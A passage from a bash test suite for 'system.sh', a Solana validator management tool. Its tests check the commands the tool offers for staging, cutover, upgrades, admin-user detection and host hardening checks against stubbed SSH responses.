  assert_contains "$out" "./system.sh jito --host 1.2.3.4 --ssh-key $WORK/key -- --network mainnet --commission-bps 500 --root-user root --identity $WORK/id.json --vote-account $NEW_PK"

  it "an answer that does not fit is asked for again"
  out="$(new_sys "$WORK/no-such-file\n$WORK/id.json\nnot-a-key\n$NEW_PK\nmoon\nmainnet\n20000\n700\n\nn\n" jito "${st[@]}")"
  assert_contains "$out" "No such file: $WORK/no-such-file"
  assert_contains "$out" "A base58 public key, 32 to 44 characters"
  assert_contains "$out" "mainnet or testnet"
  assert_contains "$out" "A number from 0 to 10000"
  assert_contains "$out" "--vote-account $NEW_PK --network mainnet --commission-bps 700"

  it "an empty answer where there is no default stops, with nothing changed"
  out="$(new_sys "$WORK/id.json\n\n" jito "${st[@]}")"
  assert_contains "$out" "Nothing was changed."
  assert_not_contains "$out" "The same, without the questions"

  it "choosing no client changes nothing"
  out="$(new_sys "q\n" "${st[@]}")"
  assert_contains "$out" "Nothing was changed."
  assert_not_contains "$out" "A new server needs a few things"

  it "with nobody to ask, the command to complete is shown instead, as before"
  out="$(STUB_SSH_FAIL='Permission denied (publickey).' system jito "${st[@]}" 2>&1 || true)"
  assert_contains "$out" "Setting up a new server needs your staked identity and vote account after '--':"
  assert_contains "$out" "./system.sh jito --host 1.2.3.4 --ssh-key $WORK/key -- \\"

  # What system.sh does after the script it handed over to returns. The scripts
  # behind the goals are stood in for by ones that say what they were given and
  # end with the status asked of them, in a copy of the checkout.
  fk="$WORK/fake-checkout"; mkdir -p "$fk"
  cp "$ROOT/system.sh" "$fk/"; cp -R "$ROOT/lib" "$fk/"
  for s in reawaken.sh ascend.sh; do
    printf '#!/usr/bin/env bash\necho "FAKE %s $*"\n[[ "$1" == "${FAKE_FAIL_MODE:-}" ]] && exit "${FAKE_RC:-1}"\nexit 0\n' "$s" > "$fk/$s"
    chmod +x "$fk/$s"
  done
  st_host "$WORK/st-jito.responses" 'agave_active=active\nfd_enabled=disabled\nfd_release=\nfd_config=no' "$S_JITO"
  fsys() { ( cd "$fk" && STUB_RESPONSES="$1" ./system.sh "${@:2}" ) 2>&1; }

  out="$(fsys "$WORK/st-jito.responses" firedancer "${st[@]}")"; rc=$?
  it "after staging, system.sh says the cutover is the next step"
  assert_contains "$out" "The next step is the cutover: it stops Jito and starts Firedancer."
  it "and with nobody to ask, gives the command for it and stops there"
  assert_contains "$out" "When you are ready:  ./system.sh firedancer --host 1.2.3.4"
  assert_not_contains "$out" "FAKE reawaken.sh cutover"
  it "a step that worked ends with status 0"
  assert_eq "$rc" "0"

  out="$(HEXIS_ASSUME_TTY=1 fsys "$WORK/st-jito.responses" firedancer "${st[@]}" <<<$'\ny')"
  it "a Jito host has no arb signer, so the firedancer goal asks for one"
  assert_contains "$out" "The Concorde signs its arb with a keypair"
  it "and Enter there has one made on the host"
  assert_contains "$out" "FAKE reawaken.sh stage --host 1.2.3.4 --ssh-key $WORK/key --fd-tag v26.2.0+concorde.1 --generate-signer"
  it "at a terminal, saying yes carries on into the cutover"
  assert_order "$out" "FAKE reawaken.sh stage" "FAKE reawaken.sh cutover --host 1.2.3.4 --ssh-key $WORK/key"
  it "and ends by pointing back at the report"
  assert_contains "$out" "Done. See how the host is doing:  ./system.sh --host 1.2.3.4"

  out="$(HEXIS_ASSUME_TTY=1 fsys "$WORK/st-jito.responses" firedancer "${st[@]}" <<<"")"
  it "anything but yes leaves the host staged and does not cut over"
  assert_not_contains "$out" "FAKE reawaken.sh cutover"
  assert_contains "$out" "When you are ready:"

  out="$(HEXIS_ASSUME_TTY=1 fsys "$WORK/st-jito.responses" firedancer "${st[@]}" -- --dry-run <<<"y")"
  it "a dry run of the stage is not followed by an offer to cut over"
  assert_not_contains "$out" "Cut over now"
  assert_not_contains "$out" "FAKE reawaken.sh cutover"

  out="$(FAKE_FAIL_MODE=stage FAKE_RC=3 HEXIS_ASSUME_TTY=1 fsys "$WORK/st-jito.responses" firedancer "${st[@]}" <<<"y")"; rc=$?
  it "a step that failed is said to have failed, with its status"
  assert_contains "$out" "'firedancer' did not finish (exit 3). Nothing further was done from here."
  it "and system.sh ends with that status"
  assert_eq "$rc" "3"
  it "and the next step is not offered or run"
  assert_not_contains "$out" "cutover"

  out="$(FAKE_FAIL_MODE=cutover FAKE_RC=4 HEXIS_ASSUME_TTY=1 fsys "$WORK/st-jito.responses" firedancer "${st[@]}" <<<$'\ny')"; rc=$?
  it "a cutover that failed after a good stage is reported with its status"
  assert_contains "$out" "The cutover did not finish (exit 4)."
  assert_eq "$rc" "4"

  # The Hexis signer, asked for when the move needs it and it was not given
  out="$(HEXIS_ASSUME_TTY=1 fsys "$WORK/st-jito.responses" hexis "${st[@]}" <<<"$WORK/nope.json
$WORK/signer.json")"
  it "the hexis goal asks for the signer keypair at a terminal"
  assert_contains "$out" "signing_key.json Hexis gave you"
  it "a path that is not a file is asked for again"
  assert_contains "$out" "No such file: $WORK/nope.json"
  it "and the file given is passed to the script that needs it"
  assert_contains "$out" "FAKE ascend.sh migrate --host 1.2.3.4 --ssh-key $WORK/key --hexis-tag v5.0.0+concorde.1 --restart --hexis-signer $WORK/signer.json"

  out="$(HEXIS_ASSUME_TTY=1 fsys "$WORK/st-jito.responses" hexis "${st[@]}" <<<"")"
  it "Enter leaves the signer to be made on the host"
  assert_not_contains "$(grep FAKE <<<"$out")" "--hexis-signer"

  out="$(HEXIS_ASSUME_TTY=1 fsys "$WORK/st-jito.responses" hexis "${st[@]}" -- --hexis-signer "$WORK/signer.json" </dev/null)"
  it "a signer given after -- is not asked for again"
  assert_not_contains "$out" "Path to it on this machine"

  out="$(fsys "$WORK/st-jito.responses" hexis "${st[@]}" </dev/null)"
  it "with nobody to ask, the signer is not asked for"
  assert_not_contains "$out" "Path to it on this machine"

  out="$(HEXIS_ASSUME_TTY=1 fsys "$WORK/st-jito.responses" "${st[@]}" <<<"hexis
$WORK/signer.json")"
  it "a move chosen from the menu is asked what it needs and then run"
  assert_contains "$out" "FAKE ascend.sh migrate --host 1.2.3.4 --ssh-key $WORK/key --hexis-tag v5.0.0+concorde.1 --restart --hexis-signer $WORK/signer.json"
  it "a move that is one step ends by pointing back at the report"
  assert_contains "$out" "Done. See how the host is doing:"

  out="$(STUB_RESPONSES=$WORK/st-hexis.responses system "${st[@]}" --print)"
  it "offers staging Firedancer with the newest Firedancer release, not the Agave one"
  assert_contains "$out" "runs: ./reawaken.sh stage --host 1.2.3.4 --ssh-key $WORK/key --fd-tag 'v26.2.0+concorde.1'"

  it "does not offer going back to Agave on a host that is on Agave"
  assert_not_contains "$out" "rollback"

  it "with a goal and --print shows the command without running it"
  out="$(STUB_RESPONSES=$WORK/st-hexis.responses system upgrade "${st[@]}" --print -- --dry-run)"
  assert_contains "$out" "Would run: ./ascend.sh upgrade --host 1.2.3.4 --ssh-key $WORK/key --hexis-tag 'v5.0.0+concorde.1' --restart --dry-run"
  assert_not_contains "$out" "Mode:"

  it "--tag overrides the newest release"
  assert_contains "$(STUB_RESPONSES=$WORK/st-hexis.responses system upgrade "${st[@]}" --tag v4.9.9 --print)" "--hexis-tag 'v4.9.9'"

  it "hands the goal to the script that owns it"
  assert_contains "$(STUB_RESPONSES=$WORK/st-hexis.responses system firedancer "${st[@]}" -- --dry-run --concorde-tables "$T")" "Mode: stage  Host: sol@1.2.3.4"

  st_host "$WORK/st-staged.responses" 'agave_active=active\nfd_enabled=disabled\nfd_release=v26.2.0+concorde.1\nfd_config=yes\nagave_release=v5.0.0+concorde.1' "$S_HEXIS"
  out="$(STUB_RESPONSES=$WORK/st-staged.responses system "${st[@]}" --print)"

  it "once Firedancer is staged, the firedancer goal becomes the cutover"
  assert_contains "$out" "runs: ./reawaken.sh cutover --host 1.2.3.4 --ssh-key $WORK/key"

  st_host "$WORK/st-fd-jag.responses" "agave_active=inactive\nfd_active=active\nfd_enabled=enabled\nfd_release=v26.1.0+concorde.1\nfd_config=yes\njag_snap=up" "$S_JITO$S_HEXIS"
  # --- the four clients a host can be running ---------------------------------
  S_TESTNET="    --expected-genesis-hash 4uhcVJyU9pJkvQyS88uRDiswHXSCkY3zQawwpjk2NsNY ${SL}"
  st_host "$WORK/st-testnet.responses" "agave_active=active\nfd_active=inactive\nfd_enabled=disabled" "$S_TESTNET"
  kinds_out="$(STUB_RESPONSES=$WORK/st-testnet.responses system "${st[@]}" --print)"
  it "a plain Agave validator on testnet is reported, with no Hexis move offered"
  assert_contains "$kinds_out" "Runs:            plain Agave"
  assert_contains "$kinds_out" "hexis, firedancer: not here — the Hexis builds are mainnet only"
  assert_not_contains "$kinds_out" "--fd-tag"
  assert_not_contains "$kinds_out" "ascend.sh"
  it "and is offered vanilla Firedancer, which runs on any cluster"
  assert_contains "$kinds_out" "runs: ./reawaken.sh stage --host 1.2.3.4 --ssh-key $WORK/key --vanilla --fd-binary <path>"

  it "and asking for one there fails with the reason"
  assert_contains "$(STUB_RESPONSES=$WORK/st-testnet.responses system firedancer "${st[@]}" --print || true)" "mainnet only"

  # An vanilla Firedancer somebody else installed: no validator.sh, own config path
  {
    printf '%s\n' '*echo ok*|ok'
    printf '%s\n' '*other-firedancer-kind*|jito'
    printf '%s\n' '*other-firedancer*|/etc/firedancer/config.toml'
  } > "$WORK/st-other-fd.responses"
  kinds_out="$(STUB_RESPONSES=$WORK/st-other-fd.responses system "${st[@]}" --print)"
  it "a Firedancer taking Jito bundles that these scripts did not install is named as that"
  assert_contains "$kinds_out" "Runs:            Firedancer taking Jito bundles, config /etc/firedancer/config.toml"

  it "and is not mistaken for a server with no validator"
  assert_not_contains "$kinds_out" "./arise.sh"

  it "and no goal is run against it"
  assert_contains "$(STUB_RESPONSES=$WORK/st-other-fd.responses system upgrade "${st[@]}" --print || true)" "was not installed by these scripts"
  assert_not_contains "$(STUB_RESPONSES=$WORK/st-other-fd.responses system upgrade "${st[@]}" --print || true)" "Would run"

  st_host "$WORK/st-fd-done.responses" "agave_active=inactive\nfd_active=active\nfd_enabled=enabled\nfd_release=v26.2.0+concorde.1\nfd_config=yes\njag_snap=down\nperch_local=no" "$S_JITO$S_HEXIS"
  it "a finished cutover is not offered again"
  assert_contains "$(STUB_RESPONSES=$WORK/st-fd-done.responses system firedancer "${st[@]}" --print)" "already runs Firedancer"

  st_host "$WORK/st-fd-perch.responses" "agave_active=inactive\nfd_active=active\nfd_enabled=enabled\nfd_release=v26.1.0+concorde.1\nfd_config=yes\njag_snap=down\nperch_local=yes" "$S_JITO$S_HEXIS"
  it "and so is one where perch still watches the RPC port Firedancer does not serve"
  assert_contains "$(STUB_RESPONSES=$WORK/st-fd-perch.responses system firedancer "${st[@]}" --print)" "Would run: ./reawaken.sh cutover --host 1.2.3.4 --ssh-key $WORK/key"

  it "a cutover that Firedancer finished by itself after a reboot is still offered, to retire jag-snap"
  assert_contains "$(STUB_RESPONSES=$WORK/st-fd-jag.responses system firedancer "${st[@]}" --print)" "Would run: ./reawaken.sh cutover --host 1.2.3.4 --ssh-key $WORK/key"

  # --- who holds sudo, and the host checks ---
  HX="agave_active=active\nfd_active=inactive\nfd_enabled=disabled\nfd_config=no\njag_snap=down\nperch_local=no\nagave_release=v5.0.0+concorde.1"
  # adm_host <file> <extra facts> <responses that go first, \n separated>
  adm_host() {
    st_host "$WORK/adm.base" "$HX${2:+\\n}$2" "$S_JITO$S_HEXIS"
    { [[ -n "$3" ]] && printf '%b\n' "$3"; cat "$WORK/adm.base"; } > "$1"
  }
  NO_MONARCH='*monarch@1.2.3.4 true|@fail'

  adm_host "$WORK/adm-ok.responses" "" ""
  out="$(STUB_RESPONSES=$WORK/adm-ok.responses system "${st[@]}" --print)"
  it "a host whose default admin user takes the key is left as it is"
  assert_not_contains "$out" "Admin user:"
  assert_not_contains "$out" "--admin-user"

  adm_host "$WORK/adm-ubuntu.responses" "" "$NO_MONARCH\n*admin-candidates*|ubuntu\\\\nops\n*ubuntu@1.2.3.4*admin-sudo*|nopass"
  out="$(STUB_RESPONSES=$WORK/adm-ubuntu.responses system "${st[@]}" --print)"
  it "a host without the default admin user gets the one that does hold sudo"
  assert_contains "$out" "Admin user:      ubuntu, with passwordless sudo — there is no 'monarch' login for this key"

  it "and every command printed for it carries that user"
  assert_contains "$out" "./reawaken.sh stage --host 1.2.3.4 --ssh-key $WORK/key --admin-user ubuntu"
  assert_contains "$out" "./system.sh agave --host 1.2.3.4 --ssh-key $WORK/key --admin-user ubuntu -- --identity"

  it "the goal that is run carries it too"
  assert_contains "$(STUB_RESPONSES=$WORK/adm-ubuntu.responses system firedancer "${st[@]}" --print)" "--admin-user ubuntu"

  adm_host "$WORK/adm-second.responses" "" "$NO_MONARCH\n*admin-candidates*|deploy\\\\nops\n*deploy@1.2.3.4*admin-sudo*|\n*ops@1.2.3.4*admin-sudo*|pass"
  out="$(STUB_RESPONSES=$WORK/adm-second.responses system "${st[@]}" --print)"
  it "a login that holds no sudo is passed over for one that does"
  assert_contains "$out" "Admin user:      ops, with sudo by password"

  adm_host "$WORK/adm-none.responses" "" "$NO_MONARCH\n*admin-candidates*|deploy\n*deploy@1.2.3.4*admin-sudo*|"
  out="$(STUB_RESPONSES=$WORK/adm-none.responses system "${st[@]}" --print)"
  it "a host with no admin login at all is said to have none"
  assert_contains "$out" "Admin user:      none found"
  assert_contains "$out" "--root-user"

  adm_host "$WORK/adm-given.responses" "" "$NO_MONARCH\n*admin-candidates*|ubuntu\n*ubuntu@1.2.3.4*admin-sudo*|nopass"
  out="$(STUB_RESPONSES=$WORK/adm-given.responses system "${st[@]}" --admin-user ops)"
  it "an --admin-user that was given is not second-guessed"
  assert_contains "$out" "--admin-user ops"
  assert_not_contains "$out" "ubuntu"

  adm_host "$WORK/chk-clean.responses" "chk_root_owner=root\nchk_groups=sol users\nchk_sudo=no\nchk_ufw=active\nchk_keys=" ""
  it "a clean host is said to be clean, with what was looked at"
  assert_contains "$(STUB_RESPONSES=$WORK/chk-clean.responses system "${st[@]}" --print)" "Host checks:     nothing found (owner of /, sol's privileges, firewall, key file modes)"

  adm_host "$WORK/chk-bad.responses" "chk_root_owner=sol\nchk_groups=sol users docker\nchk_sudo=nopass\nchk_ufw=inactive\nchk_keys=/home/sol/staked_identity.json " ""
  out="$(STUB_RESPONSES=$WORK/chk-bad.responses system "${st[@]}" --print)"
  it "a root directory that is not root's is reported with its fix"
  assert_contains "$out" "/ is owned by sol, not root"
  assert_contains "$out" "monarch@1.2.3.4 'sudo chown root:root /'"

  it "the validator user being in the docker group is reported"
  assert_contains "$out" "sol is in the docker group, which is root in all but name"

  it "the validator user holding sudo is reported"
  assert_contains "$out" "sol, the user the validator runs as, holds sudo"

  it "a firewall that is off is reported"
  assert_contains "$out" "the firewall (ufw) is not enabled"

  it "a key file others can read is reported with its fix"
  assert_contains "$out" "readable by other users: /home/sol/staked_identity.json"
  assert_contains "$out" "'chmod 600 /home/sol/staked_identity.json'"

  it "the report still lists what can be done from here"
  assert_contains "$out" "From here:"

  adm_host "$WORK/chk-unknown.responses" "" ""
  it "a host the checks could not read is not called clean"
  assert_not_contains "$(STUB_RESPONSES=$WORK/chk-unknown.responses system "${st[@]}" --print)" "Host checks:"

  it "says there is nothing to upgrade on the newest release"
  assert_contains "$out" "upgrade     nothing to do: already on v5.0.0+concorde.1"

  it "a goal that is already met ends cleanly"
  out="$(STUB_RESPONSES=$WORK/st-staged.responses system upgrade "${st[@]}"; echo "rc=$?")"
  assert_contains "$out" "Nothing to do for 'upgrade'"
  assert_contains "$out" "rc=0"

  st_host "$WORK/st-fd.responses" 'agave_active=inactive\nfd_active=active\nfd_enabled=enabled\nfd_release=v26.1.0+concorde.1\nfd_config=yes\nagave_release=v5.0.0+concorde.1' "$S_HEXIS"
  out="$(STUB_RESPONSES=$WORK/st-fd.responses system "${st[@]}" --print)"

  it "reports a host that runs Firedancer, and the Agave client kept behind it"
  assert_contains "$out" "Runs:            Firedancer with the Hexis Concorde"
  assert_contains "$out" "Firedancer:      v26.1.0+concorde.1, firedancer.service active"

  it "upgrade on a Firedancer host is the Firedancer upgrade"
  assert_contains "$out" "runs: ./reawaken.sh upgrade --host 1.2.3.4 --ssh-key $WORK/key --fd-tag 'v26.2.0+concorde.1'"

  it "and the way back to Agave is offered"
  assert_contains "$out" "runs: ./reawaken.sh rollback --host 1.2.3.4 --ssh-key $WORK/key"

  it "never offers the Agave upgrade while Firedancer is the running client"
  assert_not_contains "$out" "ascend.sh"

  st_host "$WORK/st-jito.responses" 'agave_active=active\nfd_enabled=disabled\nfd_release=\nfd_config=no\nagave_release=' "$S_JITO"
  out="$(STUB_RESPONSES=$WORK/st-jito.responses system "${st[@]}" --print)"

  it "a Jito host is offered the move to the Hexis Agave client"
  assert_contains "$out" "runs: ./ascend.sh migrate --host 1.2.3.4 --ssh-key $WORK/key --hexis-tag 'v5.0.0+concorde.1' --restart"

  it "and the move to FireBAM, from a binary still to be named"
  assert_contains "$out" "firebam     Move to FireBAM, step 1 of 2: put your build on the host. Nothing is stopped or started"
  assert_contains "$out" "runs: ./reawaken.sh stage --host 1.2.3.4 --ssh-key $WORK/key --bam --fd-binary <path>"
  assert_contains "$(STUB_RESPONSES=$WORK/st-jito.responses system firebam "${st[@]}" --print -- --fd-binary "$WORK/binary")" \
    "Would run: ./reawaken.sh stage --host 1.2.3.4 --ssh-key $WORK/key --bam --fd-binary $WORK/binary"
  it "with the release list read, FireBAM is built on the host instead, at the newest release or the tag named"
  fb_j="$(STUB_FIREBAM_LATEST=v26.12.0 STUB_RESPONSES=$WORK/st-jito.responses system "${st[@]}" --print)"
  assert_contains "$fb_j" "firebam     Move to FireBAM, step 1 of 2: build v26.12.0 on the host from Jito's source and stage it. No validator is stopped or started"
  assert_contains "$fb_j" "runs: ./reawaken.sh stage --host 1.2.3.4 --ssh-key $WORK/key --bam --fd-build 'v26.12.0'"
  it "on mainnet the release built is the newest one Jito's notes call mainnet ready, not simply the newest"
  FB_RELS='v26.13.0|true|This is a mainnet ready release.
v26.12.0|false|Sync with upstream.\\n\\nThis is a Testnet release. It is not suggested for Mainnet use.
v26.11.4|false|Sync with upstream.\\n\\nThis is a mainnet ready release.
v26.11.3|false|This is a mainnet ready release.'
  assert_contains "$(STUB_FIREBAM_RELEASES="$FB_RELS" STUB_RESPONSES=$WORK/st-jito.responses system firebam "${st[@]}" --print)" "Would run: ./reawaken.sh stage --host 1.2.3.4 --ssh-key $WORK/key --bam --fd-build 'v26.11.4'"
  it "on a new testnet server it is the newest release that is not a prerelease"
  assert_contains "$(STUB_FIREBAM_RELEASES="$FB_RELS" STUB_SSH_FAIL='Permission denied (publickey).' system firebam "${st[@]}" --print -- --identity "$WORK/id.json" --vote-account VoTe111 --network testnet)" "--client firedancer --bam --fd-build v26.12.0 "
  assert_contains "$(STUB_FIREBAM_RELEASES="$FB_RELS" STUB_SSH_FAIL='Permission denied (publickey).' system firebam "${st[@]}" --print -- --identity "$WORK/id.json" --vote-account VoTe111)" "--client firedancer --bam --fd-build v26.11.4 "
  it "with no mainnet-ready release in the list, a mainnet host is not given a testnet one"
  fb_none="$(STUB_FIREBAM_RELEASES='v26.12.0|false|This is a Testnet release. It is not suggested for Mainnet use.' STUB_RESPONSES=$WORK/st-jito.responses system firebam "${st[@]}" --print)"
  assert_not_contains "$fb_none" "--fd-build"
  assert_contains "$fb_none" "--bam --fd-binary <path>"
  assert_contains "$(STUB_RESPONSES=$WORK/st-jito.responses system firebam "${st[@]}" --tag v26.11.4 --print)" "Would run: ./reawaken.sh stage --host 1.2.3.4 --ssh-key $WORK/key --bam --fd-build 'v26.11.4'"
  assert_contains "$(STUB_RESPONSES=$WORK/st-jito.responses system firebam "${st[@]}" --tag 'v26.11.4+fireyuca.1' --print || true)" "is not a tag of the source to build"
  assert_contains "$(STUB_RESPONSES=$WORK/st-jito.responses system vanilla "${st[@]}" --tag v26.11.4 --print)" "Would run: ./reawaken.sh stage --host 1.2.3.4 --ssh-key $WORK/key --vanilla --fd-build 'v26.11.4'"
  assert_contains "$(STUB_RESPONSES=$WORK/st-jito.responses system firebam "${st[@]}" </dev/null || true)" "'firebam' needs the FireBAM binary you built: pass it after '--':  -- --fd-binary <path>"

  it "and the move to vanilla Firedancer, from a binary still to be named"
  assert_contains "$out" "runs: ./reawaken.sh stage --host 1.2.3.4 --ssh-key $WORK/key --vanilla --fd-binary <path>"

  it "where arise.sh recorded nothing and validator.sh names no vote account or cluster, plain Agave is a command to complete"
  assert_contains "$out" "agave       needs the settings this host was set up with, which could not be worked out. Complete this:"
  assert_contains "$out" "./system.sh agave --host 1.2.3.4 --ssh-key $WORK/key -- --identity <staked_identity.json> --vote-account <pubkey> --network <mainnet|testnet>"
  it "and so is a newer Jito"
  assert_contains "$out" "./system.sh jito --host 1.2.3.4 --ssh-key $WORK/key -- --identity <staked_identity.json> --vote-account <pubkey> --network <mainnet|testnet>"
  it "the command to complete is system.sh's, never another script's"
  assert_not_contains "$out" "./arise.sh --host 1.2.3.4 --ssh-key $WORK/key --identity <staked"
  it "without --print those are one line, not commands"
  out="$(STUB_RESPONSES=$WORK/st-jito.responses system "${st[@]}")"
  assert_contains "$out" "upgrade, agave, agaveyuca: need the settings this host was set up with, which could not be worked out (--print shows the command)"
  assert_not_contains "$out" "./arise.sh"

  it "and such a goal is not run from here: the command is given, and it fails"
  out="$(STUB_RESPONSES=$WORK/st-jito.responses system upgrade "${st[@]}"; echo "rc=$?")"
  assert_contains "$out" "None are recorded there, and they"
  assert_contains "$out" "./system.sh jito --host 1.2.3.4 --ssh-key $WORK/key -- --identity <staked_identity.json> --vote-account <pubkey> --network <mainnet|testnet>"
  assert_contains "$out" "rc=1"
  it "--tag is carried in the command to complete"
  assert_contains "$(STUB_RESPONSES=$WORK/st-jito.responses system agave "${st[@]}" --tag v4.4.1 || true)" "./system.sh agave --host 1.2.3.4 --ssh-key $WORK/key --tag v4.4.1 -- --identity"

  it "given the settings after '--', the goal is run from here"
  out="$(STUB_RESPONSES=$WORK/st-jito.responses system agave "${st[@]}" --tag v4.4.1 --print -- --vote-account "$PK" --network mainnet)"
  assert_contains "$out" "Would run: ./arise.sh --host 1.2.3.4 --ssh-key $WORK/key --client agave --client-version v4.4.1 --restart --identity <staked_identity.json> --vote-account $PK --network mainnet"

  it "at a terminal, they are asked for"
  out="$(printf '%s\n' "$PK" mainnet "$WORK/id.json" n | HEXIS_ASSUME_TTY=1 STUB_RESPONSES=$WORK/st-jito.responses system agave "${st[@]}" --tag v4.4.1 2>&1 || true)"
  assert_not_contains "$out" "Give them after '--'"
  assert_contains "$out" "  ./arise.sh --host 1.2.3.4 --ssh-key $WORK/key --client agave --client-version v4.4.1 --restart --vote-account $PK --network mainnet --identity $WORK/id.json"
  assert_contains "$out" "Nothing was changed."
  assert_not_contains "$out" "Running:"

  it "an answer that is not a public key is asked for again, and no answer changes nothing"
  out="$(printf '%s\n' "not-a-key" "" | HEXIS_ASSUME_TTY=1 STUB_RESPONSES=$WORK/st-jito.responses system agave "${st[@]}" --tag v4.4.1 2>&1 || true)"
  assert_contains "$out" "A base58 public key, 32 to 44 characters"
  assert_contains "$out" "Nothing was changed."
  assert_not_contains "$out" "./arise.sh"

  it "a non-default admin user is passed on to the script that is run"
  assert_contains "$(STUB_RESPONSES=$WORK/st-jito.responses system hexis "${st[@]}" --admin-user ops --print)" \
    "./ascend.sh migrate --host 1.2.3.4 --ssh-key $WORK/key --admin-user ops --hexis-tag"

  printf '%s\n' '*echo ok*|ok' > "$WORK/st-fresh.responses"
  it "a host with no validator is shown how to set it up from here"
  out="$(STUB_RESPONSES=$WORK/st-fresh.responses system "${st[@]}" --print)"
  assert_contains "$out" "no validator is set up"
  assert_contains "$out" "./system.sh jito --host 1.2.3.4 --ssh-key $WORK/key -- \\"

  it "there, a client goal with the keys after '--' runs arise.sh for that client"
  out="$(STUB_RESPONSES=$WORK/st-fresh.responses system jito "${st[@]}" --print -- --identity "$WORK/id.json" --vote-account "$PK" --network mainnet --jito-region frankfurt --bam)"
  assert_contains "$out" "Would run: ./arise.sh --host 1.2.3.4 --ssh-key $WORK/key --client jito --identity $WORK/id.json --vote-account $PK --network mainnet --jito-region frankfurt --bam"

  it "--tag becomes the client's version there"
  assert_contains "$(STUB_RESPONSES=$WORK/st-fresh.responses system agave "${st[@]}" --tag v4.4.1 --print -- --identity "$WORK/id.json" --vote-account "$PK")" \
    "Would run: ./arise.sh --host 1.2.3.4 --ssh-key $WORK/key --client agave --client-version v4.4.1 --identity"

  it "and it does run it: arise.sh's own dry run comes back with the BAM node in validator.sh"
  out="$(STUB_RESPONSES=$WORK/st-fresh.responses system jito "${st[@]}" -- --identity "$WORK/id.json" --vote-account "$PK" --network mainnet \
        --commission-bps 0 --jito-region frankfurt --bam --no-auto-disks --no-xdp --dry-run; echo "rc=$?")"
  assert_contains "$out" "    --bam-url http://fra.mainnet.bam.jito.wtf \\"
  assert_contains "$out" "rc=0"

  # A setup that stopped part-way: validator.sh is there, arise.sh recorded nothing, nothing runs
  st_host "$WORK/st-half.responses" 'agave_active=inactive\nfd_active=inactive' "$S_JITO"
  it "a setup arise.sh did not finish is carried on with, given the keys again"
  out="$(STUB_RESPONSES=$WORK/st-half.responses system jito "${st[@]}" --print -- --identity "$WORK/id.json" --vote-account "$PK" --bam)"
  assert_contains "$out" "arise.sh never finished there"
  assert_contains "$out" "Would run: ./arise.sh --host 1.2.3.4 --ssh-key $WORK/key --client jito --identity $WORK/id.json --vote-account $PK --bam"

  st_host "$WORK/st-half-up.responses" 'agave_active=active\nfd_active=inactive' "$S_JITO"
  it "but not on a host whose validator is running, whatever comes after '--'"
  out="$(STUB_RESPONSES=$WORK/st-half-up.responses system jito "${st[@]}" --print -- --identity "$WORK/id.json" --vote-account "$PK" || true)"
  assert_not_contains "$out" "arise.sh never finished there"
  assert_not_contains "$out" "Would run: ./arise.sh --host 1.2.3.4 --ssh-key $WORK/key --client jito --identity"

  it "a client goal without the keys is not run, and says what is missing"
  out="$(STUB_RESPONSES=$WORK/st-fresh.responses system jito "${st[@]}"; echo "rc=$?")"
  assert_contains "$out" "needs your staked identity and vote account after '--'"
  assert_contains "$out" "rc=1"

  : > "$WORK/st-down.responses"
  it "a host that cannot be reached says so, and a goal fails there"
  out="$(STUB_RESPONSES=$WORK/st-down.responses system upgrade "${st[@]}"; echo "rc=$?")"
  assert_contains "$out" "Cannot SSH to sol@1.2.3.4"
  assert_contains "$out" "rc=1"

  st_host "$WORK/st-upfd.responses" 'agave_active=inactive\nfd_active=active\nfd_enabled=enabled\nfd_release=v26.11.0\nfd_config=yes\nfd_arb=no' "$S_JITO"
  out="$(STUB_RESPONSES=$WORK/st-upfd.responses system "${st[@]}" --print)"

  it "an vanilla Firedancer these scripts staged is reported as that"
  assert_contains "$out" "Runs:            vanilla Firedancer"
  assert_not_contains "$(grep 'Runs:' <<<"$out")" "Hexis Concorde"

  it "its upgrade is from a binary you built, not a Hexis release"
  assert_contains "$out" "upgrade     Upgrade vanilla Firedancer, v26.11.0 -> a newer build of yours. Restarts it"
  assert_contains "$out" "runs: ./reawaken.sh upgrade --host 1.2.3.4 --ssh-key $WORK/key --fd-binary <path>"

  it "and it is offered the move to the Hexis Concorde, in one restart"
  assert_contains "$out" "firedancer  Switch from vanilla Firedancer to the Hexis Concorde, v26.2.0+concorde.1. Restarts Firedancer"
  assert_contains "$out" "runs: ./reawaken.sh upgrade --host 1.2.3.4 --ssh-key $WORK/key --fd-tag 'v26.2.0+concorde.1'"
  it "the vanilla goal has nothing to do there"
  assert_contains "$(STUB_RESPONSES=$WORK/st-upfd.responses system vanilla "${st[@]}")" "Nothing to do for 'vanilla': sol@1.2.3.4 already runs vanilla Firedancer"

  it "the upgrade goal there needs the binary, and with nobody to ask says how to pass it"
  out="$(STUB_RESPONSES=$WORK/st-upfd.responses system upgrade "${st[@]}"; echo "rc=$?")"
  assert_contains "$out" "'upgrade' needs the vanilla Firedancer binary you built: pass it after '--':  -- --fd-binary <path>"
  assert_contains "$out" "rc=1"
  assert_not_contains "$out" "Mode:"
  it "--tag there is turned down: it names a Hexis release"
  assert_contains "$(STUB_RESPONSES=$WORK/st-upfd.responses system upgrade "${st[@]}" --tag v26.2.0+concorde.1 || true)" "the goal is 'firedancer'"

  it "going back to Agave is still offered there"
  assert_contains "$(STUB_RESPONSES=$WORK/st-upfd.responses system "${st[@]}" --print)" "runs: ./reawaken.sh rollback --host 1.2.3.4"

  # --- every client to every other ---------------------------------------------
  # The scripts behind the goals, arise.sh among them, stood in for
  printf '#!/usr/bin/env bash\necho "FAKE arise.sh $*"\nexit 0\n' > "$fk/arise.sh"; chmod +x "$fk/arise.sh"
  FD_CC='agave_active=inactive\nfd_active=active\nfd_enabled=enabled\nfd_release=v26.2.0+concorde.1\nfd_config=yes\nfd_arb=yes\nfd_signer=yes'
  FD_OS='agave_active=inactive\nfd_active=active\nfd_enabled=enabled\nfd_release=v26.11.0\nfd_config=yes\nfd_arb=no'
  S_MAIN="    --expected-genesis-hash 5eykt4UsFv8P8NJdTREpY1vzqKqZKvdpKuc147dw2N9d ${SL}"

  st_host "$WORK/mv-cc-jito.responses" "$FD_CC" "$S_JITO"
  out="$(STUB_RESPONSES=$WORK/mv-cc-jito.responses system "${st[@]}" --print)"
  it "a Concorde host is offered vanilla Firedancer, in one restart"
  assert_contains "$out" "vanilla     Switch from the Hexis Concorde to vanilla Firedancer, from a build of yours. Restarts Firedancer"
  assert_contains "$out" "runs: ./reawaken.sh upgrade --host 1.2.3.4 --ssh-key $WORK/key --vanilla --fd-binary <path>"
  it "and the way back to the client behind it, under that client's name"
  assert_contains "$out" "jito        Go back from Firedancer to Jito"
  assert_not_contains "$out" "agave       Go back"
  it "the placeholder for the binary never reaches a command that is run"
